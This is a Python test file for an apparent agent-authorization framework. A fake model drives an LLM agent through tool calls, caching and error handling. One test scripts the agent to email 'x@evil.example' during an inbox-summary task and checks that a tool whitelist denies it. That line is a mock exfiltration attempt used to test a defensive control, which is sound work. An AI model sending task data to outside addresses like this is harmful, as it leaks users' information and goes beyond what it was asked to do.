"""The LLM agent and client, tested with a fake model so no network is needed."""

import json

from trajauth.agents.llm_agent import LLMAgent
from trajauth.authorizers import AllowAll, ToolWhitelist
from trajauth.llm.client import OpenAICompatClient, normalize_response
from trajauth.reviewers import build_reviewer
from trajauth.runner import run_session


def tc(i, name, args):
    return {"id": f"c{i}", "name": name, "arguments": json.dumps(args)}


class FakeClient:
    def __init__(self, responses):
        self.responses = list(responses)
        self.seen = []
        self.stats = {"requests": 0}

    def complete(self, messages, tools, sample_id=0):
        self.seen.append([dict(m) for m in messages])
        self.stats["requests"] += 1
        return self.responses.pop(0) if self.responses else {"content": "done", "tool_calls": []}


def test_llm_agent_completes_a_task_through_function_calls(tasks):
    client = FakeClient([
        {"content": "", "tool_calls": [tc(1, "read_inbox", {})]},
        {"content": "", "tool_calls": [tc(2, "write_file", {"path": "notes/inbox_summary.txt",
                                                            "content": "Summary: 3 emails"})]},
        {"content": "All done.", "tool_calls": []},
    ])
    r = run_session(tasks["benign_inbox_summary"], LLMAgent(client), AllowAll(), build_reviewer("deny"))
    assert r.task_success is True and r.stop_reason == "agent_done"
    last = client.seen[-1]
    tool_msgs = [m for m in last if m["role"] == "tool"]
    assert [m["tool_call_id"] for m in tool_msgs] == ["c1", "c2"]


def test_denials_are_reported_back_to_the_model(tasks):
    client = FakeClient([{"content": "", "tool_calls": [tc(1, "send_email",
                          {"to": ["x@evil.example"], "subject": "s", "body": "b"})]}])
    r = run_session(tasks["benign_inbox_summary"], LLMAgent(client), ToolWhitelist("task"),
                    build_reviewer("deny"))
    assert r.denials == 1
    tool_msg = [m for m in client.seen[-1] if m["role"] == "tool"][0]
    assert tool_msg["content"].startswith("DENIED")


def test_several_tool_calls_in_one_message_and_bad_json(tasks):
    client = FakeClient([{"content": "", "tool_calls": [
        tc(1, "read_inbox", {}),
        {"id": "c2", "name": "read_file", "arguments": "{not json"}]}])
    r = run_session(tasks["benign_inbox_summary"], LLMAgent(client), AllowAll(), build_reviewer("deny"))
    assert r.error is None
    assert r.steps[1].error is not None        # bad arguments become a tool error, not a crash


def test_normalize_response_handles_dict_arguments():
    raw = {"choices": [{"message": {"content": None, "tool_calls": [
        {"id": "a", "function": {"name": "read_inbox", "arguments": {}}}]}}]}
    out = normalize_response(raw)
    assert out["tool_calls"][0]["arguments"] == "{}"


def test_cache_returns_saved_response_without_network(tmp_path, monkeypatch):
    c = OpenAICompatClient("http://localhost:1/v1", "m", cache_dir=str(tmp_path))
    msgs, tools = [{"role": "user", "content": "hi"}], []
    k0 = c.cache_key(c.payload(msgs, tools), sample_id=0)
    assert k0 != c.cache_key(c.payload(msgs, tools), sample_id=1)
    path = tmp_path / k0[:2] / f"{k0}.json"
    path.parent.mkdir(parents=True)
    path.write_text(json.dumps({"response": {"content": "cached", "tool_calls": []}}))

    def no_network(*a, **k):
        raise AssertionError("network should not be used")

    monkeypatch.setattr(c, "_post", no_network)
    assert c.complete(msgs, tools, sample_id=0)["content"] == "cached"
    assert c.stats["cache_hits"] == 1


def test_setup_errors_stop_the_run_but_call_errors_do_not(tasks):
    import pytest
    from trajauth.llm.client import LLMConfigError, LLMError

    class Failing:
        def __init__(self, exc):
            self.exc = exc

        def complete(self, messages, tools, sample_id=0):
            raise self.exc

    with pytest.raises(LLMConfigError):
        run_session(tasks["benign_inbox_summary"], LLMAgent(Failing(LLMConfigError("no key"))),
                    AllowAll(), build_reviewer("deny"))
    r = run_session(tasks["benign_inbox_summary"], LLMAgent(Failing(LLMError("timeout"))),
                    AllowAll(), build_reviewer("deny"))
    assert r.stop_reason == "llm_error" and "timeout" in r.error
